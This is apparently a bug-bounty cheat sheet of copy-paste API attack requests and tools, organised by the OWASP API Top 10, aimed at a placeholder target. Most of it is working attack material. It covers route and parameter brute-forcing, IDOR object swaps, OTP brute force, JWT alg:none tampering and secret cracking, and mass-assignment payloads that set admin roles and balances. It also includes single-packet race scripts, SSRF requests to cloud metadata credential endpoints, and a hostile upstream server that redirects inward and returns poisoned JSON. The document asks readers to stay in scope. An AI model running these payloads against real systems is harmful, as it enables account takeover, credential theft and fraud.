# Payload & Tooling Library (copy-paste)

Scoped, copy-paste requests and the tools to run them at scale. Replace `‹…›`
placeholders; use your own accounts, tenants, and collaborator host; respect rate
limits. Legend: `‹…›` · `▸` · `⚑` · `★`.

---

## Discovery

```bash
# spec sweep
for p in swagger.json openapi.json api-docs v2/api-docs v3/api-docs swagger/v1/swagger.json \
         .well-known/openapi openapi.yaml swagger-ui.html redoc postman.json; do
  echo "== $p =="; curl -sk -o /dev/null -w '%{http_code}\n' "https://api.‹target›/$p"; done

# OpenAPI → method+path list
curl -s https://api.‹target›/openapi.json \
 | jq -r '.paths|to_entries[]|.key as $p|.value|keys[]|ascii_upcase+" "+$p'

# endpoints from JS
cat js_urls.txt | while read u; do curl -s "$u"; done > all.js
grep -oE '"/(api|v[0-9]|graphql|internal)[a-zA-Z0-9_/{}.-]*"' all.js | sort -u

# historical / zombie paths
gau api.‹target› | grep -oE '/api/[^"? ]+' | sort -u

# Kiterunner (API-route brute)
kr scan https://api.‹target› -w routes-large.kite -x 20 -j 100 --ignore-length=1053
kr scan https://api.‹target› -A=apiroutes-latest -H 'Authorization: Bearer ‹JWT›'

# ffuf path + version sweep
ffuf -u https://api.‹target›/api/v1/FUZZ -w SecLists/Discovery/Web-Content/api/api-endpoints.txt -mc all -fc 404
ffuf -u https://api.‹target›/api/vFUZZ/users -w <(seq 0 5) -mc 200

# JSON param mining
arjun -u https://api.‹target›/api/users/me -m JSON
x8 -u https://api.‹target›/api/users -X POST -b '{}' -w params.txt
```

### JSON property wordlist (mass assignment / hidden params)
```
role is_admin isAdmin admin superuser is_staff permissions scopes grant_type
status state verified approved active enabled emailVerified email_verified
balance credit points price amount discount total paid
id user_id owner_id account_id tenant_id org_id workspace_id parent_id
accountType plan tier type internal debug test createdAt updatedAt
```

---

## API1 — BOLA / IDOR

```http
# id swap (B's token, A's object)
GET /api/users/‹A-id›/profile HTTP/1.1
Host: api.‹target›
Authorization: Bearer ‹B-token›
```
```bash
# bounded enumeration (prove the space, don't dump it)
ffuf -u https://api.‹target›/api/invoices/FUZZ -w <(seq 1000 1010) \
  -H 'Authorization: Bearer ‹me›' -mc 200
```
```
# HPP / "me" / wildcard / tenant swaps
GET /api/users?id=‹me›&id=‹victim›
GET /api/users/me/documents/‹other-doc-id›
GET /api/orgs/‹other-org›/members          X-Tenant-Id: ‹other-org›
```

## API2 — Auth / tokens

```http
# login / OTP brute (Turbo Intruder; check per-IP AND per-account AND per-token)
POST /api/verify-otp HTTP/1.1
Content-Type: application/json

{"token":"‹session›","otp":"§000000§"}
```
```bash
jwt_tool ‹JWT› -T                               # tamper claims interactively
jwt_tool ‹JWT› -X a                             # alg:none
jwt_tool ‹JWT› -C -d wordlist.txt               # crack HS256 secret
hashcat -m 16500 jwt.txt wordlist.txt           # offline HMAC crack
# key in URL → move to header to keep using it
curl -s 'https://api.‹target›/data?api_key=‹key›'
curl -s https://api.‹target›/data -H 'X-Api-Key: ‹key›'
# replay-after-logout check: capture Bearer, log out, resend — still 200?
```

## API3 — BOPLA (excessive exposure + mass assignment)

```bash
# excessive data exposure: dump every scalar field, grep secrets
curl -s https://api.‹target›/api/users/me -H 'Authorization: Bearer ‹t›' \
 | jq 'paths(scalars) as $p|{($p|join(".")):getpath($p)}' \
 | grep -iE 'pass|hash|secret|token|ssn|mfa|role|internal|balance|salary|private'
```
```http
# mass assignment (privilege + value + nested + type-confusion)
PATCH /api/users/me HTTP/1.1
Content-Type: application/json

{"email":"x@y.z","role":"admin","isAdmin":true,"emailVerified":true,
 "balance":1000000,"account":{"role":"admin"},"permissions":["*"]}
```

## API4 / API6 — consumption & flows

```
GET /api/users?limit=100000000              GET /api/items?page[size]=all
GET /api/users/1?expand=orders.items.product.reviews.author.orders
POST /api/users/lookup {"ids":[1,2, … ,100000]}
POST /api/coupons/redeem {"code":"WELCOME10"}     # replay N / N accounts
# race (single-packet): Turbo Intruder race-single-packet or Burp "parallel last-byte"
```
```python
# Turbo Intruder — single-packet race (20 parallel single-use redemptions)
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=1, engine=Engine.BURP2)
    for i in range(20):
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')
def handleResponse(req, interesting):
    table.add(req)
```

## API7 — SSRF (API delivery; exploitation → ../ssrf)

```http
POST /api/import HTTP/1.1
Content-Type: application/json

{"url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
```
```
POST /api/webhooks {"callbackUrl":"http://‹collab›.oast.site/"}   # confirm fetch, then pivot inward
GCP: http://metadata.google.internal/computeMetadata/v1/   (header Metadata-Flavor: Google)
# bypass ladder (dec/hex/octal IP, [::], nip.io, redirect) → ../ssrf
```

## API8 — misconfig

```bash
# CORS reflection
curl -sI https://api.‹target›/api/users/me -H 'Origin: https://attacker.test' -H 'Cookie: ‹sess›' \
 | grep -i 'access-control-allow'
# method tampering / override
curl -sX OPTIONS https://api.‹target›/api/users/42 -i | grep -i allow
curl -sX POST https://api.‹target›/api/users/42 -H 'X-HTTP-Method-Override: DELETE'
# actuator / debug
for e in env heapdump mappings configprops health metrics; do
  curl -s -o /dev/null -w "$e %{http_code}\n" https://api.‹target›/actuator/$e; done
```
```http
# content-type confusion (JSON allowlist → form/xml)
POST /api/users HTTP/1.1
Content-Type: application/x-www-form-urlencoded

role=admin&isAdmin=true
```

## API9 — inventory

```
GET /api/v1/users/‹victim›                       # downgrade from v2
Accept: application/vnd.‹target›.v1+json         # header-pinned downgrade
https://staging-api.‹target›/api/users/‹victim›  # non-prod host
```

## API10 — unsafe consumption

```python
# stand up a hostile "upstream" the target imports, return poison + redirect
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(302)                                   # redirect → SSRF
        self.send_header('Location','http://169.254.169.254/latest/meta-data/'); self.end_headers()
    def do_POST(self):
        self.send_response(200); self.send_header('Content-Type','application/json'); self.end_headers()
        self.wfile.write(b'{"name":"<svg onload=1>","role":"admin","amount":0}')  # poison
HTTPServer(('0.0.0.0',8000),H).serve_forever()
```

---

## Toolbox

### Proxy / manual
- **Burp Suite** — Repeater, Intruder, **Turbo Intruder** (brute + single-packet race),
  Collaborator (SSRF/OOB), match-and-replace (swap tokens), **OpenAPI Parser** /
  "Import OpenAPI", **Param Miner** ("Guess JSON parameter names"), **JSON Web Tokens** /
  **JWT Editor**, **Content Type Converter**, **Autorize** / **AutorizePro** (authz),
  **Logger++**. Caido/ZAP as alternatives.

### Authorization
- **Autorize** (BApp; needs Jython) — set the low-priv token; it replays every browsed
  request as that user and flags `enforced / bypassed / is enforced??`. The fastest
  BOLA+BFLA sweep. **AutorizePro** adds AI-assisted triage.
  > [Autorize](https://github.com/PortSwigger/autorize).

### Discovery / recon
- **Kiterunner** (`kr`) — API-route brute from an OpenAPI corpus; `.kite` wordlists
  (`routes-small`/`routes-large`, `-A` Assetnote lists).
- **ffuf** / **feroxbuster** — path + version fuzzing; SecLists `Discovery/Web-Content/api/*`.
- **Arjun** / **x8** / Param Miner — JSON parameter discovery.
- **LinkFinder** / **xnLinkFinder** / **katana -jc** / JS-miner — endpoints from JS.
- **gau** / **waybackurls** — historical / zombie endpoints.
- **jadx** / **apktool** / **Frida** + **objection** — mobile API capture + unpinning.
- **Postman** — import collections/specs; environment-driven replay.

### Tokens / crypto
- **jwt_tool**, **hashcat -m 16500** (JWT HMAC crack), **jwcrypto**/**pyjwt** for forging.

### Scanners / automation
- **nuclei** — templated API checks (exposed specs, actuator, CORS, known CVEs, default
  creds); write custom templates per target.
- **mitmproxy** — scriptable intercept, esp. for mobile/device traffic.
- **sqlmap / ghauri** (SQLi via API bodies → `../sqli`), **NoSQLMap** (→ `../nosqli`).
- **restler** / schemathesis — spec-driven API fuzzing (stateful).

> ⚑ Scanner/Autorize hits are leads, not findings — a content-length coincidence looks
> like a bypass. Reproduce manually with two real accounts and a raw request/response
> before reporting. Keep all activity in scope and within program rate limits.
